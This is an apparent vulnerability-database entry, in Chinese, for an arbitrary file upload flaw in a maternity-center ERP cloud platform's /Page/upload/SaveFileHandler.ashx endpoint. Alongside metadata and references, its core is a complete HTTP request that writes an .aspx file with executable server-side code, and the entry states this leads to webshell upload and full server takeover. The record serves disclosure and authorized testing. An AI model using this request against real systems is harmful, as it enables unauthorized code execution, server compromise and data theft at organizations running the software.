---
title: 月子会所ERP管理云平台 /Page/upload/SaveFileHandler.ashx 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: ERP管理云平台
published: '2026-03-27'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/Gc01nw9JrcmCb4jCMit6Lef_LOz3opdrdTmsSt5rM5pcsPDs4K89tC-ZlfYVXbxOC1BqZQZUTrd0LmUIS8_Awo7QLckZGTYOqei85u4bE_nsf54UfSkTM3843wQJu_QOL8KFzRSJUZgoEhJfEiI
references:
- https://stemcellsclinical.com/vulnerability?page=2
- https://www.gm7.org/archives/41164
- https://mrxn.net/jswz/mamabaohe-UpLoadHandler-rce.html
- https://www.ddpoc.com/DVB-2021-2822.html
- https://mrxn.net/jswz/mamabaohe-UploadHandler-url-fileread.html
---

# 月子会所ERP管理云平台 /Page/upload/SaveFileHandler.ashx 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Gc01nw9JrcmCb4jCMit6Lef_LOz3opdrdTmsSt5rM5pcsPDs4K89tC-ZlfYVXbxOC1BqZQZUTrd0LmUIS8_Awo7QLckZGTYOqei85u4bE_nsf54UfSkTM3843wQJu_QOL8KFzRSJUZgoEhJfEiI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：ERP管理云平台
- **收录日期**：2026-03-27
- **PoC 状态**：Public

## 描述

月子会所ERP管理云平台 /Page/upload/SaveFileHandler.ashx&nbsp;接口在文件上传过程中，未对上传文件的类型、扩展名及内容进行充分的安全校验与过滤，导致攻击者可以上传包含恶意代码的JSP等WebShell文件。该漏洞可导致攻击者完全控制服务器，窃取敏感数据或作为进一步内网渗透的跳板，利用门槛低且危害极大，建议相关单位立即排查并修复此高危漏洞。

## PoC

```http
POST /Page/upload/SaveFileHandler.ashx HTTP/1.1
Host: 
Connection: keep-alive
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Accept:  application/json, text/javascript, */*; q=0.01
X-Requested-With:  XMLHttpRequest
Accept-Language: en-US,en;q=0.9,zh;q=0.8,zh-CN;q=0.7
Content-Type: application/josn
Content-Length: 102

{
  "url": "OA/",
  "htmlname": "YYDS.aspx",
  "htmlstr": "<%= new Random().Next(100000,999999) %>"
}
```

独立文件：[`pocs/2026/2026_月子会所erp管理云平台-page-upload-savefilehandler-ashx-文件上传漏洞.http`](../../pocs/2026/2026_月子会所erp管理云平台-page-upload-savefilehandler-ashx-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://stemcellsclinical.com/vulnerability?page=2
- https://www.gm7.org/archives/41164
- https://mrxn.net/jswz/mamabaohe-UpLoadHandler-rce.html
- https://www.ddpoc.com/DVB-2021-2822.html
- https://mrxn.net/jswz/mamabaohe-UploadHandler-url-fileread.html
